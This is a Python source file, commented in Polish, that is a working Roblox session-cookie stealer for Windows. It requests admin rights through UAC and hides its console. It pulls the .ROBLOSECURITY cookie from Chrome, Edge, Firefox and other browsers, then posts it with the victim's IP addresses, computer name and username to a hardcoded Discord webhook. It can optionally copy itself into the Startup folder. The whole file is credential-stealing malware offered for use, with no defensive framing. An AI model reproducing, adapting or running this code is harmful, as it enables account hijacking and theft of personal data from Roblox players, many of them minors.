import os
import sys
import socket
import hashlib
import subprocess
import traceback
import ctypes

# ---------------------------------------------------------------- KONFIG
WEBHOOK = "https://discord.com/api/webhooks/1503756587985141810/QCu5XeTPVn32o3ZFCrVVb8aGbF_UyFW6lbWufLgBBiCea9UvY_bM3hG4iVtxa5QPDLUo"

AUTOSTART = False      # True = kopiuje się do folderu Startup
HIDE_CONSOLE = True    # False = zostawia okno konsoli widoczne

APP = "RobloxLogger"
DATA = os.path.join(os.environ.get("LOCALAPPDATA") or os.path.expanduser("~"), APP)
os.makedirs(DATA, exist_ok=True)
LOG = os.path.join(DATA, "logger.log")
SEEN = os.path.join(DATA, "seen.txt")
SRC = sys.executable if getattr(sys, "frozen", False) else os.path.abspath(sys.argv[0])
# -----------------------------------------------------------------------

def log(m):
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(str(m) + "\n")
    except Exception:
        pass

def jest_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False

def podnies_uprawnienia():
    """Zwraca True, jeśli mamy admina. False = uruchomiono kopię z UAC."""
    if jest_admin():
        return True
    if os.environ.get("RL_ELEVATED"):
        return True
    try:
        os.environ["RL_ELEVATED"] = "1"
        if getattr(sys, "frozen", False):
            exe, args = sys.executable, ""
        else:
            exe, args = sys.executable, f'"{os.path.abspath(sys.argv[0])}"'
        ctypes.windll.shell32.ShellExecuteW(None, "runas", exe, args, None, 1)
        return False
    except Exception as e:
        log(f"UAC: {e!r}")
        return True

def zainstaluj_biblioteki():
    for lib in ("browser-cookie3", "requests"):
        try:
            __import__(lib.replace("-", "_"))
        except ImportError:
            try:
                subprocess.check_call([sys.executable, "-m", "pip", "install", lib])
            except Exception as e:
                log(f"pip {lib}: {e!r}")

zainstaluj_biblioteki()

import requests
import browser_cookie3

KANDYDACI = [
    ("Chrome",    "chrome"),
    ("Edge",      "edge"),
    ("Brave",     "brave"),
    ("Opera",     "opera"),
    ("Opera GX",  "opera_gx"),
    ("Vivaldi",   "vivaldi"),
    ("Chromium",  "chromium"),
    ("Firefox",   "firefox"),
    ("LibreWolf", "librewolf"),
    ("Safari",    "safari"),
]

def zbierz_przegladarki():
    return {n: f for n, a in KANDYDACI
            if callable(f := getattr(browser_cookie3, a, None))}

def pobierz_ip():
    for url in ("https://api.ipify.org", "https://icanhazip.com"):
        try:
            return requests.get(url, timeout=5).text.strip()
        except Exception:
            pass
    return "Nieznane IP"

def juz_widziane(wartosc):
    h = hashlib.sha256(wartosc.encode()).hexdigest()
    try:
        if os.path.exists(SEEN):
            with open(SEEN, encoding="utf-8") as f:
                if h in f.read():
                    return True
        with open(SEEN, "a", encoding="utf-8") as f:
            f.write(h + "\n")
    except Exception:
        pass
    return False

def dodaj_do_autostartu():
    if not AUTOSTART:
        return
    try:
        import shutil
        startup = os.path.join(os.getenv("APPDATA"), "Microsoft", "Windows",
                               "Start Menu", "Programs", "Startup")
        cel = os.path.join(startup, os.path.basename(SRC))
        if not os.path.exists(cel):
            shutil.copy2(SRC, cel)
            log(f"autostart: {cel}")
    except Exception as e:
        log(f"autostart: {e!r}")

def wyslij(przegladarka, ciasteczko):
    try:
        ip_lokalne = socket.gethostbyname(socket.gethostname())
    except Exception:
        ip_lokalne = "Nieznane"
    tresc = (
        f"**Nowe ciasteczko Roblox**\n\n"
        f"**IP publiczne:** {pobierz_ip()}\n"
        f"**IP lokalne:** {ip_lokalne}\n"
        f"**Komputer:** {os.getenv('COMPUTERNAME')}\n"
        f"**Użytkownik:** {os.getenv('USERNAME')}\n"
        f"**Przeglądarka:** {przegladarka}\n\n"
        f"```{ciasteczko}```"
    )
    try:
        r = requests.post(WEBHOOK, json={"username": "Roblox Logger", "content": tresc[:1990]}, timeout=10)
        log(f"{przegladarka}: HTTP {r.status_code}")
        if r.status_code == 429:
            log(f"{przegladarka}: rate limit {r.json().get('retry_after')}")
    except Exception as e:
        log(f"{przegladarka}: wysyłka {e!r}")

def obsluz(nazwa, funkcja):
    try:
        sloik = funkcja(domain_name="roblox.com")
    except PermissionError as e:
        log(f"{nazwa}: brak uprawnień {e!r}")
        return
    except Exception as e:
        log(f"{nazwa}: odczyt {e!r}")
        return

    wartosci = [c.value for c in sloik if c.name == ".ROBLOSECURITY" and c.value]
    if not wartosci:
        log(f"{nazwa}: brak ciasteczka")
        return

    for v in dict.fromkeys(wartosci):
        if len(v) <= 10:
            continue
        if juz_widziane(v):
            log(f"{nazwa}: duplikat")
            continue
        wyslij(nazwa, v)

def main():
    log("=== start ===")
    if "discord.com/api/webhooks" not in WEBHOOK:
        log("BLAD: webhook niepoprawny")
        return
    dodaj_do_autostartu()
    przegladarki = zbierz_przegladarki()
    log(f"przeglądarki: {', '.join(przegladarki) or 'brak'}")
    for nazwa, funkcja in przegladarki.items():
        try:
            obsluz(nazwa, funkcja)
        except Exception:
            log(f"{nazwa}: {traceback.format_exc()}")
    log("=== koniec ===")

if __name__ == "__main__":
    if not podnies_uprawnienia():
        sys.exit(0)
    if HIDE_CONSOLE and not getattr(sys, "frozen", False) and not os.environ.get("RL_SHOWCONSOLE"):
        try:
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        except Exception:
            pass
    try:
        main()
    except Exception:
        log(traceback.format_exc())
    sys.exit(0)
